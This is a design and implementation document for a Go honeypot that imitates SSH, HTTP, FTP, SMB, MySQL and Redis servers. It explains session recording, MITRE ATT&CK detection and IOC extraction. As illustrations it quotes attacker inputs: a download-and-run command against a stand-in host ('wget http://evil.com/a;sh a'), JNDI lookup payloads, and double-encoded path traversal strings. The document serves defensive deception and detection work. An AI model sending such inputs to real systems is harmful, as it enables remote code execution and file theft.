# Implementation

## File Structure

The codebase follows standard Go project layout. Public types live in `pkg/types/`, everything else is in `internal/`. Each honeypot service gets its own package named after the Unix daemon convention (sshd, httpd, ftpd, smbd, mysqld, redisd). This avoids conflicts with Go's stdlib packages.

```
internal/
├── sshd/           # SSH (most complex: shell, filesystem, commands, keys)
│   ├── server.go   # Auth callbacks, session limit, channels and requests
│   ├── shell.go    # Interactive terminal with x/term, MOTD, command loop, recording
│   ├── line.go     # Splits "uname -a; id" into the commands to run
│   ├── commands.go # 25+ fake command handlers
│   ├── filesystem.go # In-memory /etc/passwd, /proc/cpuinfo, etc.
│   └── hostkey.go  # Generates and stores the RSA, ECDSA, and Ed25519 host keys
├── httpd/          # HTTP (WordPress/phpMyAdmin fakes, login capture, scanner and exploit detection)
├── ftpd/           # FTP (PASV and EPSV modes, upload capture, state machine)
├── smbd/           # SMB (NetBIOS framing, negotiate only)
├── mysqld/         # MySQL (binary wire protocol, greeting, auth, queries)
├── redisd/         # Redis (RESP reader with limits, fake keyspace)
├── netutil/        # Accept loop with timeouts and a panic guard, used by all but HTTP
├── event/          # Publisher, fan-out pub/sub bus, worker pool processor, forwarder, storage
├── store/          # PostgreSQL (pgxpool) + Redis streaming
├── outage/         # Tells an outage of PostgreSQL from a mistake, repeats writes until it is over
├── mitre/          # ATT&CK technique index + sliding window detector
├── intel/          # IOC extraction, SSH/HTTP fingerprinting, STIX, blocklists
├── api/            # Chi REST router + WebSocket handler
├── config/         # YAML + env loading, all constants
├── session/        # Thread-safe tracker, journal, asciicast v2 recorder
├── geo/            # GeoIP lookup, download and renewal of its databases
├── ratelimit/      # Per-IP token buckets for connections and events
├── testkit/        # Runs one service or an empty database for a test, holds small GeoIP databases
└── ui/             # Terminal banner, colors, spinner, symbols
```

## Building the SSH Honeypot

The SSH service is the flagship. It creates an `ssh.ServerConfig` with callbacks that accept any password or public key, then listens for connections.

The server offers three host keys, as OpenSSH does on Ubuntu: RSA, ECDSA, and Ed25519. Many old bots know only the first two. With an Ed25519 key alone, they would hang up during the handshake, before they have tried a single password. `LoadOrGenerateHostKeys` creates the keys on the first start and stores them, because a server whose keys change with every restart does not look like a real one.

A password counts as a login as soon as it arrives. A public key takes two steps. The client first asks whether the server would accept the key, and only then proves that it has the private half. Asking is enough to find out where a stolen public key is in use, and it is not a login. `PublicKeyCallback` therefore only says yes, and `VerifiedPublicKeyCallback`, which the library calls after it has checked the proof, records the login with the key and its fingerprint.

When a client connects, the server completes the SSH handshake. The client then opens a session channel and sends requests on it: `pty-req` with the size of its terminal, and after that `shell`, or `exec` with a single command. For a shell, `shell.interact` writes an Ubuntu MOTD banner and enters a read-eval-print loop on an `x/term.Terminal` with a realistic prompt. `shell.execute` answers an `exec` request, which is what most bots send.

`handleSession` takes the requests in a loop and runs the shell in a goroutine next to it. That split matters. The SSH library queues 16 requests per channel, and when the queue is full, it stops reading from the whole connection. A loop that waited for the shell would freeze the session as soon as somebody dragged the edge of the terminal window, because every step sends a `window-change` request. For the same reason the loop only stores the new size, and the shell applies it before the next prompt.

File transfers and tunnels are refused, but the attempt is recorded. `sftp` asks for a subsystem, and so does the `scp` of OpenSSH 9 and later. That is stored as the command `subsystem sftp`. An attempt to open a tunnel, with `ssh -L` or `ssh -R`, is stored as an exploit event that names the host and port.

One SSH connection can carry many sessions. `handleChannels` accepts ten at a time, which is also OpenSSH's default (`MaxSessions`), and refuses the next one with the same message OpenSSH uses. The limit protects memory: the SSH library lets a client send up to 2 MiB into each open channel before anybody reads it. For that reason a session keeps its slot until the client confirms that the channel is closed.

Each line typed by the attacker goes to `DispatchCommand` in commands.go. Bots rarely send a single command. They send `uname -a; id` or `cd /tmp && wget ...` and compare the answer with that of a real system. `splitLine` therefore splits the line first, the way a shell does. `run` then looks up the handler of each command by its name. The `ls` command, for example, reads from the in-memory `FakeFS`, which contains realistic files like `/etc/passwd` with plausible user entries, `/proc/cpuinfo` with Intel CPU info, and `/etc/ssh/sshd_config`.

Every handler also leaves an exit status, which is 127 for a command that does not exist. It decides whether the command after `&&` or `||` runs. The last one is sent to the client in an `exit-status` message, because `ssh` hands it on to the script that called it: `ssh host nosuchcommand; echo $?` prints 127.

Between the client and the `term.Terminal` sits `recordedChannel`. Its `Read` method looks at the keys before the terminal does, for two reasons. The terminal takes Ctrl-C for the end of the input, which would log the attacker out where bash only drops the line. And it keeps a key sequence whose end has not arrived yet in a buffer of 256 bytes. Once that buffer is full, the terminal asks for zero more bytes, gets them at once, and asks again, forever. A client could keep a CPU core busy with 300 bytes, even after it had hung up. `Read` answers that request with an error, and the shell ends.

The entire session is recorded using the `session.Recorder`, which writes asciicast v2 format. This format uses newline-delimited JSON: a header line with terminal dimensions, followed by event lines with `[timestamp, "o", "output data"]` tuples. The terminal does not write to the SSH channel directly but through a `recordedChannel`, which passes every byte on to the client and to the recorder. A replay therefore shows what the attacker saw, with the prompt and the echo of every key. Typed lines are stored a second time as `"i"` events, which a player ignores, and window sizes as `"r"` events, which it applies. The client of an `exec` request sees no prompt, so the recording adds a line with the prompt and the command.

There is one recorder per connection, not per channel. The file is named after the session, and an attacker who opens a second shell on the same connection would otherwise overwrite the recording of the first.

A recording stays in memory until the session ends, so it stops at 1 MiB with the line `[recording truncated]`. That is room for about 2,000 ordinary commands from a script, or half as many typed by hand, because every keystroke is echoed on its own.

## Building the HTTP Honeypot

The honeypot serves a fake WordPress, a fake phpMyAdmin, and traps such as `/.env` and `/wp-config.php` that no page links to. Every request goes through `capture`. It reads the body, answers with the page that `route` finds, and then publishes what the client sent: the request itself, every login in it, the scanner that its user agent names, and the attacks that `requestExploits` finds.

Attackers encode characters, often twice, to get past filters that decode only once: `..%252f` turns into `..%2f`, and only a second round turns that into `../`. `exploitTags` in exploit.go therefore searches the text as it was sent and again after each round of decoding, up to five. An escape that is not valid stays as it is, because that is a trick, too. `%%32%65` is a percent sign, an encoded `2`, and an encoded `e`. One round turns it into `%2e`, and the next one into a dot. This is how CVE-2021-42013 got past the path check of Apache 2.4.50.

A JNDI lookup can also be disguised, as in `${${lower:j}ndi:ldap://...}`. The pattern does not try to resolve that. An ordinary request never has one lookup inside another, so the nesting itself gives the attack away.

The fields of a login form go through `parseForm` in decode.go and not through the parser of the standard library, which drops a field whose encoding is broken. `pwd=100%` is such a field, because the percent sign starts no escape. The login would be stored with a blank password that nobody has sent. PHP, which the honeypot claims to run, keeps the percent sign, and so does `parseForm`.

A honeypot that claims to be Apache must not answer in the words of Go. That is why routes.go does without `http.ServeMux`. The router of the standard library answers some requests itself, among them two that scanners love: `GET /../../etc/passwd` gets a redirect to the clean path, and `CONNECT`, which looks for an open proxy, gets `404 page not found`. All errors come from errors.go instead, which has the pages of a real Apache.

The server in `net/http` goes one step further and refuses a broken request before any handler sees it. `Host: ${jndi:ldap://evil.example/a}` is such a request, and so is a TLS handshake on the plain port. Nothing would be recorded, and the answer, `400 Bad Request: malformed Host header`, gives Go away as well.

connection.go solves both. A listener wraps every connection, and the wrapper keeps the first 2 KiB of each request until `capture` claims it. Whatever nobody has claimed when the connection closes belongs to a request that never reached a handler, and it is published as raw text. In the same way, a write to an unclaimed connection can only be the library's own answer, so the wrapper sends Apache's error page instead.

`Start` returns only after the last connection has ended. `http.Server.Close` closes the connections but does not wait for the handlers, so `followConnection` counts them. Otherwise the event bus would already be closed when the last requests are published.

## Building the SMB Honeypot

The SMB service answers a single message, the negotiate request, and closes the connection. That answer has to be correct all the same, because the scanners that matter use real SMB libraries. `smb2Header` sets the flag that marks a message as a reply and copies the message ID of the request. A client drops a message without them.

The request lists the SMB versions that the client speaks, and the server has to choose one of them. The honeypot speaks 2.1 and 2.0.2, and it tells a client that offers only SMB 3 that no version fits, with the status `STATUS_NOT_SUPPORTED`. The list is stored with the event, since it says a lot about the tool behind it.

## Building the MySQL Honeypot

MySQL uses a binary wire protocol. Every packet has a 4-byte header: 3 bytes for payload length (little-endian) and 1 byte for sequence number.

The server sends a Greeting packet when a client connects. This packet includes the protocol version (10), server version string ("5.7.42"), a connection ID, and a 20-byte authentication salt split into two parts. The greeting format must be exact. MySQL clients check specific byte offsets and will reject connections with malformed greetings.

After the greeting, the client sends an authentication packet with its username and a response that is computed from the password and the salt. The password itself never crosses the wire. `captured` in handler.go stores the salt and the response as one hash, in the format that hashcat (mode 11200) and John the Ripper (`mysqlna`) read, so a weak password can be found offline. `newSalt` draws a new salt for every connection, as a real server does. A fixed one would be the same in every installation, and a single search would find all of them. The honeypot always responds with an OK packet to let the client in.

In the command phase, the honeypot handles COM_QUERY (0x03) by looking up what the query asks for. `SELECT @@version` and `SELECT VERSION()` return the version of the greeting, and `SELECT @@version_comment LIMIT 1`, which the official client sends right after the login, returns "MySQL Community Server (GPL)". `SHOW DATABASES` returns a result set with "information_schema", "mysql", "performance_schema", and "sys". The result set encoding uses MySQL's length-encoded integer format and column definition packets, each with correct sequence numbering.

## Building the FTP Honeypot

FTP is text-based, which makes it simpler than MySQL but introduces state management. An FTP session is a state machine: the client starts in an unauthenticated state, sends USER and PASS to authenticate, then issues commands.

The `ftpConn` struct tracks three states (init, user-provided, authenticated). The USER command stores the username and advances state. The PASS command publishes a credential event and advances to authenticated. After authentication, the client can issue PWD, CWD, LIST, STOR, and other commands.

A command ends at a newline, and nothing forces a client to ever send one. `readLine` therefore reads into a fixed 8 KiB buffer. A longer line gets `500 Command line too long` and ends the session. The working directory has a limit for the same reason. `CWD` accepts any name, so a client could go one level deeper with every command. A path above 4 KiB, which is also the limit on Linux, gets `File name too long`.

PASV mode is the interesting part. The client sends PASV, and the server opens a new TCP listener, then tells the client the IP and port in a specific format: `227 Entering Passive Mode (h1,h2,h3,h4,p1,p2)`. The client connects to this data channel for file transfers.

Neither the port nor the address can be left to chance. Docker forwards only ports that were published in advance, so `listenPassive` takes a free port from the range in `HIVE_FTP_PASSIVE_PORTS`. Inside a container the server also sees only a private address, which no outside client can reach. `HIVE_FTP_PASSIVE_IP` names the public one. The newer EPSV command needs no address at all: its reply, `229 Entering Extended Passive Mode (|||port|)`, contains only the port, and the client connects to the host it already talks to. For a moment the data port is open to everybody, so `acceptData` ignores connections from any other address than the client's.

Active mode stays unsupported on purpose. With `PORT`, the client names an address and the server connects to it, so an attacker could make the honeypot open connections to any host. The reply is `502 Command not implemented`.

For file uploads (STOR), the honeypot accepts up to 1MB of data on the data channel. `uploadEvent` in upload.go publishes an event with the name, size, SHA-256, MD5, and MIME type, so you can look the hash up in a malware database. The content travels with the event in `Event.File`, which is left out of the JSON, and `SaveRecord` stores it in the `captured_files` table together with the event. The hash of an incomplete file matches no other copy, so an upload that was cut short is marked as `truncated`.

## Building the Redis Honeypot

Redis speaks RESP. A client library sends each command as an array of strings, and every string is preceded by its length:

```
*2\r\n$3\r\nGET\r\n$1\r\nk\r\n
```

That is an array of two strings, `GET` with three bytes and `k` with one. A line that does not start with `*` is an inline command, which is what you send when you type into `nc`.

The attacker chooses every number in that format, and the reader in `redisd/protocol.go` treats them that way. `readArguments` rejects a count that is not a plain number or is above 1,024. `readBulk` rejects a length that is negative or larger than what is left of the 1 MiB one command may use. Only then are the numbers used to loop and to read. The buffer grows as bytes arrive, so announcing 1 MiB without sending it does not reserve 1 MiB. A rejected command gets the protocol error a real Redis server sends, and the connection closes.

Replies need a limit too. A client can store one large value and then ask for it thousands of times without reading an answer. `replyWriter` has a fixed buffer that is flushed after every command, so such a client only blocks itself. The fake keyspace holds 4 MiB, and after that `SET` fails with the `OOM command not allowed` error of a full Redis server.

The imitated server has no password, and `handleAuth` answers what a real one without a password does. `AUTH <password>` gets an error that says so, and `AUTH <username> <password>` gets `WRONGPASS`, since no such user exists. Both are stored as failed logins. The user `default` does exist and needs no password, so `AUTH default` succeeds with any, and that is stored as a successful login. `INFO` shows a `run_id`, which a real server draws at random whenever it starts. `newIdentity` does the same, because a fixed value would give away every installation of Hive at once.

## GeoIP Lookup

`Lookup.Resolve` asks two databases about an address. One knows the country, the city, and the coordinates, the other one the number and the owner of the network. Both are files in the MaxMind format, a binary tree with one level for each bit of an address. A lookup is a walk of at most 128 steps, even in a file of 125 MB, and the reader maps that file into memory instead of loading it.

`KeepCurrent` in download.go runs for as long as hive does. Every hour it checks whether a file is missing or older than 30 days, and if so, downloads it. DB-IP publishes new files at the start of a month, under names like `dbip-city-lite-2026-12.mmdb.gz`. For some hours the new one can be missing, and then `request` asks for that of the month before. It gets there by going back as many days as the month has had so far. Going back one month with `AddDate(0, -1, 0)` fails on March 31, because Go turns February 31 into a day in March.

A server can also accept a connection and then send nothing. `download` gives up after 30 minutes, and neither the other file nor the next attempt should have to wait for that. `update` therefore downloads both files at the same time, and `KeepCurrent` creates its ticker before the first attempt. A ticker created afterwards would start the hour until the next attempt only when the failed one is over.

A download that breaks off must not cost hive the file it already has. `download` therefore unpacks into a second file that ends in `.part`. Two checks follow. The archive ends with its checksum and length, which the gzip reader compares, and `maxminddb.Open` looks for the metadata that every database has. Only then does `os.Rename` put the new file in the place of the old one. A rename happens at once or not at all, so there is never half a database under the name that the next start reads.

Neither check would notice if two processes wrote into the same `.part` file, for example because somebody started hive twice. The second one would empty the file, and the first one would go on where it was, with nothing but zeros in the gap between them. The checksum would still be right, because it belongs to what has arrived and not to what is in the file, and the metadata comes last and would be intact. `download` therefore puts random characters into the name, so every download has a file of its own. That has a price: a process that is killed leaves a file behind that no later download overwrites. `database.removeLeftovers` deletes such a file once it is older than any download can be.

Four workers look up addresses all the time, and one of them could be busy in the old file. Closing the reader takes that file out of memory, and a worker that still reads there ends the whole process with a memory fault that no `recover` catches. `database.find` therefore holds a read lock during the lookup, and `database.replace` closes the old reader only when it has the write lock.

## MITRE Detection Engine

The detector in `mitre/detector.go` combines two detection strategies.

Single-event rules fire immediately when a matching event arrives. For most of them the type of the event is enough. A successful login is T1078, an upload is T1105, and an exploit event is T1190. The services publish exploit events themselves, because only they can tell an attack in their protocol from an ordinary command or request.

A command from the SSH shell goes to `classifyCommand` in commands.go, which splits the line into the commands it runs and looks up the program of each in a table. In `cd /tmp && wget http://...` it finds `cd` and `wget`, and `wget` maps to T1105. Words that only introduce a program are skipped, as is the value of their options: in `sudo -u root wget http://...` the program is `wget`, not `root`. A script in `sh -c '...'` is split in the same way. Searching the line for the word would be simpler but wrong: `iptables stop` contains `top`, which stands for Process Discovery (T1057). Only paths such as `/etc/passwd` and the names of crypto miners are matched as plain text, because they can appear anywhere. FTP, MySQL, and Redis have no shell, so their commands are stored without a technique.

Multi-event rules maintain per-IP state. The `ipState` struct has four fields: `authHits` (a slice of timestamps), `services` (a map of service types to their last-seen time), `lastScan` (when a scan was last reported), and `lastSeen` (when the address was last heard of). On each authentication event, the timestamp is appended to `authHits`, old entries outside the 5-minute window are pruned, and if 5 or more remain, T1110 (Brute Force) is detected. Only the newest 5 are kept, so the thousandth login costs no more than the sixth. On each event that opens a session, which is a connection or an HTTP request, the service type is recorded, and if 3 or more distinct services have been contacted within 60 seconds, T1046 (Network Service Discovery) is detected. `lastScan` silences the rule for the next 60 seconds, so one scan counts once.

Most addresses connect once and never return, and an attacker with an IPv6 network has more addresses than fit into any memory. `forgetIdle` therefore drops every state that is older than the longest window. The events themselves trigger it, at most once in five minutes, so it needs no goroutine of its own.

The detector uses a mutex to protect the per-IP state map, since events from different services arrive on different goroutines.

`Detect` returns `[]*types.MITREDetection` rather than plain technique ID strings. Each object is fully populated: session ID, technique ID, tactic resolved from the embedded index (`reconnaissance`, `credential-access`, `execution`, etc.), confidence (100 for all rule matches), source IP, service type, the triggering event type as evidence, and detection timestamp. These objects are used in two ways. The processor appends the technique IDs to the event's `Tags` slice, so they survive in the event record for filtering. It also leaves the detections in `Event.Detections`, and `SaveRecord` stores each of them in the `mitre_detections` table, so the MITRE heatmap has real data to render.

The list of techniques in index.go fills the heatmap. It holds exactly what the rules can report, and `TestCatalogHoldsWhatTheDetectorReports` fails when the two differ. If you add a rule, add its technique to the list and to the table in the README.

## IOC Extraction

The storage workers hand every event to `intel.Extractor`. The source address becomes an IOC if it is public. URLs are found with a regular expression in the text that the attacker wrote: shell commands, SQL and Redis commands, and the path, query, and body of web requests. Commands were written for a shell, so a URL in them ends where a shell would end the word. In `wget http://evil.com/a;sh a` it is `http://evil.com/a`. A single `&` ends it as well, because it sends the download to the background and starts the next command, but not if the URL is in quotes. A web request is different. There `&` separates the parameters of a URL and is part of it. One event yields at most 16 URLs, and none above 2,048 characters, because PostgreSQL cannot index values much longer than that.

`UpsertIOCs` writes the IOCs of an event sorted by type and value, and `SaveRecord` always writes them before the attacker. The order matters because four workers write at the same time, each in a transaction of its own. If two of them see the same two URLs and lock the rows in opposite order, each waits for the other, and PostgreSQL has to cancel one of them.

## STIX Export

The `intel/stix.go` file writes STIX 2.1 bundles as JSON. A bundle contains an Identity SDO (representing the honeypot system) and one Indicator SDO per IOC. `WriteSTIXBundle` encodes them one at a time straight into the HTTP response, because the export holds every stored IOC. With 500,000 addresses the document has about 215 MB, and `compose.yml` gives the whole backend 512 MB.

Each indicator includes a STIX pattern expression. For IPv4 addresses, the pattern is `[ipv4-addr:value = '1.2.3.4']`. For file hashes, it is `[file:hashes.'SHA-256' = 'abc...']`. For user-agents, the pattern navigates to `[network-traffic:extensions.'http-request-ext'.request_header.'User-Agent' = '...']`. The attacker chooses the value between the quotes, so a quote or backslash in it is escaped. Otherwise a crafted user agent could turn an indicator into one that matches everything.

UUIDs are generated using UUID v4 via `uuid.New()` from the google/uuid library. Each object gets a type prefix: `identity--uuid`, `indicator--uuid`, `bundle--uuid`. UUID v4 is the correct choice here: STIX 2.1 (Section 2.9) says that domain objects and bundles SHOULD use UUIDv4, and that every identifier MUST contain a UUID as defined in RFC 4122. That RFC ends with version 5, so a strict reader may reject UUID v7 (time-ordered), which was standardized in 2024.

## Event Bus Internals

The bus uses Go's `sync.RWMutex` for subscriber management. Publishing takes a read lock (allowing concurrent publishes), while subscribing takes a write lock. The publish path iterates over all subscribers, checks if the subscriber's topic set includes the event's topic or the wildcard "all" topic, and calls `offer`, which ends in a non-blocking select.

```go
size := capturedBytes(ev)
if s.queued+size > config.DefaultMaxQueuedBytes {
	return false
}

select {
case s.ch <- ev:
	s.sizes = append(s.sizes, size)
	s.queued += size
	return true
default:
	return false
}
```

The `default` case means if the channel is full, the event is dropped for that subscriber. This is the key design decision: producers are never blocked by slow consumers. `Publish` counts what `offer` turned away, and `ReportDrops` logs the number every ten seconds.

The size check covers the other way to run out of room. A channel of 10,000 events is harmless while events are small, but a single event can hold a megabyte of attacker input. `offer` first subtracts the events the subscriber has already taken, then drops the new one if the queue would hold more than 32 MiB.

`runServe` in `cli/serve.go` empties the queues when the process is asked to stop. It stops the services first and waits for their connections to end, then closes the bus, and the records as soon as the processor has emptied the bus. Requests to the dashboard API get two seconds to finish. The workers do not see the signal. They run until the closed channel is empty, for at most ten seconds, so the last thing an attacker did before a restart is stored too. Only if the database is away at that moment is the rest lost, and the log says how many events that were.

## Session Tracking

The `session.Tracker` is a thread-safe in-memory map from session ID to `types.Session`. It uses an `RWMutex` with read locks for lookups and write locks for mutations.

Persistence is wired through two callbacks registered at startup in `serve.go`, and both hand the session to a `session.Journal`. `SetOnStart` fires when `Start()` creates a new session, which writes the initial record (IP, port, service type, start time) to PostgreSQL before the attacker has even authenticated. `SetOnEnd` fires when `End()` removes the session, which writes the final state: command count, username, client version, and end timestamp. `SaveSession` is an upsert, so a session can be written any number of times, and the last write has all of it. A session that has ended is not changed any more, so a start that arrives late does not open it again.

The journal exists because of when `SetOnStart` fires: before the client has received a single byte. If the callback wrote to PostgreSQL itself, a database that hangs would silence every honeypot at once. `Journal.Record` only puts a copy of the session into a queue, and one background goroutine writes it. One goroutine is enough, and it keeps the order, so the end of a session is never overwritten by its start. If the database is away, or a write hangs for longer than 30 seconds, this goroutine writes the same session again until it is stored, while the others wait in the queue.

During a session, services call `IncrCommandCount()` and `SetLogin()` to accumulate state in the in-memory struct. MITRE techniques are not part of it. The processor classifies events in the background, often after the session has ended, so the store reads the techniques of a session from `mitre_detections` when somebody asks for it. When the connection closes, `End()` removes the session from the map and fires `onEnd` with the mutex already released.

The "Active Sessions" number on the dashboard is `Count()`, the size of that map. `Active()` returns a snapshot of the sessions themselves.

## Rate Limiting

The per-IP rate limiter uses `golang.org/x/time/rate.Limiter` (token bucket algorithm). Each IP gets its own limiter, created on first connection. A background goroutine runs every 10 minutes and removes limiters for IPs that have not been seen recently, preventing memory growth.

`serve.go` creates two of them. The first counts connections, and for HTTP requests. An address gets ten at once and then one per second, and `Allow` turns the rest away. That alone would not protect the pipeline, because one open connection can carry any number of commands, and each becomes an event with a GeoIP lookup, MITRE detection, and several database writes.

The second limiter is the event budget: 200 events at once and then 50 per second, where every 4 KiB of captured data costs as much as one more event. `Publisher.Publish` calls `Wait` on it after an event is on the bus. The service that called `Publish` stands still meanwhile, so a client that floods has to wait for its next answer. Slowing it down is better than dropping its events: they are evidence, and other attackers do not lose theirs.

## Frontend Architecture

The React frontend uses a layered architecture:

**Core layer**: Axios HTTP client with a response interceptor that normalizes errors into typed `ApiError` objects. React Router v7 browser router. A Zustand WebSocket store that maintains a buffer of the 200 most recent live events and a running total event counter. The WebSocket store implements exponential backoff reconnection starting at 1 second and capping at 30 seconds, so the dashboard recovers automatically from backend restarts without a page refresh.

**API layer**: TypeScript types that mirror the Go types, and TanStack Query v5 hooks for each endpoint. The types are derived from Zod v4 schemas in `api/types`. Responses are not checked against the schemas, so a change to the API has to be made on both sides. Hooks use the named query strategies in `core/api/query.config.ts`: `live` (refetched every 10s) for the event list and the overview numbers, `slow` (60s) for attackers, countries, credentials, the heatmap, and the credits for the locations, `standard` (whenever the page opens) for sessions and IOCs, and `static` (once) for the MITRE technique catalog.

A failed request must not look like a quiet day. When a first load fails, the `LoadState` component shows the reason where the data would be, and a number on the dashboard becomes a dash. When a refresh fails, the page keeps the data it has, and `handleQueryCacheError` raises a Sonner toast. `LoadState` gets the `failureReason` of the query and not its `error`. With no data to show, `error` is empty again while the next refresh and its retries are running, and an outage would read "LOADING ..." for much of the time.

**Component layer**: Reusable UI components (StatCard, ServiceBadge, EventFeed, Pagination, LoadState, AttackMap, GeoCredit, SessionPlayer) that compose into pages. The AttackMap uses react-leaflet, but the world behind the markers is a drawing that ships with the dashboard. A map service would want an API key sooner or later, and it would learn who watches the sensor and when. The GeoCredit names the sources of the stored locations, which is a condition of their licenses. It belongs on every page that shows a location, and `locations.test.tsx` checks those pages. The SessionPlayer uses xterm.js to replay asciicast v2 recordings with play/pause/speed controls, in a terminal of the size that the attacker had.

**Page layer**: Six pages (Dashboard, Events, Sessions, Attackers, MITRE, Intel) that combine components with data from hooks. A session has its own page with the replay and everything that was captured: commands, queries, requests, and passwords. React renders those values as text, so markup sent by an attacker is shown and never interpreted.

**Tooling**: Biome handles both linting and formatting (replacing ESLint + Prettier with a single config). Vitest runs the tests of the pages, with an imitated browser and prepared API responses. SCSS modules with OKLCH color tokens (`_tokens.scss`) provide the design system — OKLCH gives perceptually uniform color manipulation for the threat severity palette.

## Build and Deploy

Development:
```bash
just dev-up          # Start all services via Docker Compose

just dev-start postgres redis  # Or start only the databases
just dev-serve       # and run the backend locally
cd frontend && pnpm dev  # Start Vite dev server with proxy
```

Tests:
```bash
just test            # Everything in Go that needs no database
just test-db         # Storage and end-to-end tests on a real PostgreSQL
just test-frontend   # Pages of the dashboard
```

`just test-db` starts a PostgreSQL container without network access, runs the tests inside it, and removes it again. Every test creates its own empty database, so the first start on a new server is covered as well.

Production:
```bash
just up -d           # Multi-stage Docker build + nginx reverse proxy
```

The production build compiles the Go binary with `CGO_ENABLED=0` into a `scratch` container (no OS, just the binary and the root certificates that it needs for HTTPS), and builds the React app into static files served by nginx. The migrations are embedded in the binary, so the image does not carry them separately. `compose.yml` limits the backend to one CPU and 512 MB of memory. `GOMEMLIMIT` is a little lower, so the garbage collector frees memory before the container reaches its limit. The nginx config proxies `/api/*` to the backend and `/ws/*` with WebSocket upgrade headers.
